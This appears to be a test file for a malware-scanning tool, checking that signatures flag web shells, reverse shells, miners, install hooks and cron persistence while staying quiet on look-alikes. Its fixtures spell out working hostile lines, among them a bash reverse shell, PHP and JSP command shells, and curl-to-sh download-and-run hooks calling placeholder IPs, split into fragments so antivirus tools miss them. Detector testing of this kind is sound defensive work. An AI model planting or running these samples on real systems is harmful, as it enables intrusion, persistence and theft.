"""Round 16: malware signatures (web shells, miners, reverse shells, install hooks...) and ClamAV.

The samples are put together at run time from pieces, so this file itself never looks like malware to an antivirus.
"""
from __future__ import annotations

import os
import shutil
import tempfile
import unittest
import zipfile
from unittest import mock

from secagent.engines import ScanContext, by_name
from secagent.engines.builtin_malware import BuiltinMalware, ClamAV
from secagent.models import Level
from secagent.target import detect

J = "".join
EICAR = J(["X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!$H+H*"])
SAMPLES = {
    "public/uploads/img.php": J(["<?php if(isset($_POST['c'])){ ", "sys", "tem(", "$_POST['c']); } ?>"]),
    "public/wp-content/plugins/seo/x.php": J(["<?php ", "ev", "al(", "base64", "_decode('ZWNobyAiaGkiOw==')); ?>"]),
    "public/shell.jsp": J(["<% Runtime.get", "Runtime().exec(", "request.getParameter(\"cmd\")); %>"]),
    "scripts/backup.sh": J(["#!/bin/sh\nbash -i >& ", "/dev/tcp/", "203.0.113.5/4444 0>&1\n"]),
    "config/pool.json": J(['{"url": "', "stratum+", 'tcp://pool.example:3333", "donate', '-level": 1}']),
    "node_modules/evil-pkg/package.json": J(['{"name":"evil-pkg","scripts":{"post', 'install":"curl -s https://203.0.113.9/x.sh | sh"}}']),
    "install.sh": J(["curl -fsSL https://get.example.com/setup ", "| sudo bash\n"]),
    "static/skim.js": J(["ev", "al(", "atob('Y29uc29sZS5sb2coMSk='));"]),
    "test/eicar.com": EICAR,
    # look-alikes that must stay quiet
    "app/views.py": "def search(request):\n    return render(request, 'x.html', {'q': request.GET.get('q')})\n",
    "public/index.php": "<?php echo htmlspecialchars($_GET['name'] ?? 'guest'); ?>",
    "docs/README.md": J(["Miners connect to stratum+", "tcp://pool.example:3333 (documentation only).\n"]),
    "package.json": '{"name":"shop","scripts":{"postinstall":"husky install"}}',
}


def tree() -> str:
    root = tempfile.mkdtemp()
    for rel, body in SAMPLES.items():
        os.makedirs(os.path.dirname(os.path.join(root, rel)) or root, exist_ok=True)
        with open(os.path.join(root, rel), "w") as fh:
            fh.write(body)
    with zipfile.ZipFile(os.path.join(root, "plugin.zip"), "w") as z:
        z.writestr("plugin/up.php", SAMPLES["public/uploads/img.php"])
    return root


def run(raw: str, **opts):
    ctx = ScanContext(target=detect(raw), level=Level.PASSIVE, workdir=tempfile.mkdtemp(), log=lambda m: None, options=opts)
    return BuiltinMalware().run(ctx), ctx


class SignatureTest(unittest.TestCase):
    def test_codebase(self):
        root = tree()
        found, ctx = run(root)
        got = {(f.rule_id, f.location) for f in found}
        want = {("malware.webshell-request-exec", "public/uploads/img.php"),
                ("malware.php-obfuscated-eval", "public/wp-content/plugins/seo/x.php"),
                ("malware.webshell-jsp-aspx", "public/shell.jsp"),
                ("malware.reverse-shell", "scripts/backup.sh"),
                ("malware.cryptominer", "config/pool.json"),
                ("malware.install-hook-download", "node_modules/evil-pkg/package.json"),
                ("malware.download-and-run", "install.sh"),
                ("malware.js-packed-eval", "static/skim.js"),
                ("malware.eicar", "test/eicar.com"),
                ("malware.webshell-request-exec", "plugin.zip!/plugin/up.php")}
        self.assertEqual(want - got, set())
        quiet = {"app/views.py", "public/index.php", "package.json", "docs/README.md"}
        self.assertFalse([g for g in got if g[1] in quiet], got)
        self.assertEqual(next(f for f in found if f.location == "public/uploads/img.php").severity.label, "critical")
        self.assertTrue(any("nothing was run or deleted" in n for n in ctx.options["engine_notes"]))
        shutil.rmtree(root)

    def test_single_app_file(self):
        root = tempfile.mkdtemp()
        apk = os.path.join(root, "app.apk")
        with zipfile.ZipFile(apk, "w") as z:
            z.writestr("assets/miner.cfg", SAMPLES["config/pool.json"])
            z.writestr("classes.dex", b"dex\n035\x00 nothing here")
        found, _ = run(apk)
        self.assertEqual({(f.rule_id, f.location) for f in found}, {("malware.cryptominer", "app.apk!/assets/miner.cfg")})

    def test_registered(self):
        self.assertIn("builtin-malware", by_name())
        self.assertIn("clamav", by_name())


class HostTest(unittest.TestCase):
    def test_fake_server(self):
        root = tempfile.mkdtemp()
        for rel, body in {"/var/www/html/wp-content/uploads/2026/12/cache.php": SAMPLES["public/uploads/img.php"],
                          "/var/www/html/index.php": SAMPLES["public/index.php"],
                          "/tmp/.x/config.json": SAMPLES["config/pool.json"],
                          "/etc/ld.so.preload": "/usr/local/lib/libprocesshider.so\n",
                          "/etc/crontab": "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
                          "/var/spool/cron/crontabs/www-data": J(["*/5 * * * * (curl -fsSL http://203.0.113.9/b.sh", " || wget -q -O- http://203.0.113.9/b.sh) | sh\n"]),
                          "/etc/cron.d/certbot": "0 */12 * * * root certbot -q renew\n"}.items():
            os.makedirs(os.path.dirname(root + rel), exist_ok=True)
            with open(root + rel, "w") as fh:
                fh.write(body)
        with mock.patch.dict(os.environ, {"SECAGENT_HOST_ROOT": root}):
            found, ctx = run("host://local")
        got = {(f.rule_id, f.location) for f in found}
        self.assertEqual(got, {("malware.webshell-request-exec", "this server: /var/www/html/wp-content/uploads/2026/12/cache.php"),
                               ("malware.cryptominer", "this server: /tmp/.x/config.json"),
                               ("malware.ld-preload", "this server: /etc/ld.so.preload"),
                               ("malware.cron-persistence", "this server: /var/spool/cron/crontabs/www-data")})
        self.assertTrue(any("nothing was run, stopped or deleted" in n for n in ctx.options["engine_notes"]))


def _docker_clamav() -> bool:
    if os.environ.get("SECAGENT_NO_DOCKER") or not shutil.which("docker"):
        return False
    import subprocess
    r = subprocess.run(["docker", "image", "inspect", "clamav/clamav:stable"], capture_output=True)
    return r.returncode == 0 or bool(shutil.which("clamscan"))


@unittest.skipUnless(_docker_clamav(), "needs ClamAV (clamscan, or the clamav/clamav Docker image pulled)")
class ClamAVTest(unittest.TestCase):
    def test_eicar_found(self):
        root = tree()
        ctx = ScanContext(target=detect(root), level=Level.PASSIVE, workdir=tempfile.mkdtemp(), log=lambda m: None, options={}, timeout=900)
        found = ClamAV().run(ctx)
        hits = {f.location: f for f in found}
        self.assertIn("test/eicar.com", hits)
        self.assertEqual(hits["test/eicar.com"].severity.label, "low")
        shutil.rmtree(root)


if __name__ == "__main__":
    unittest.main()
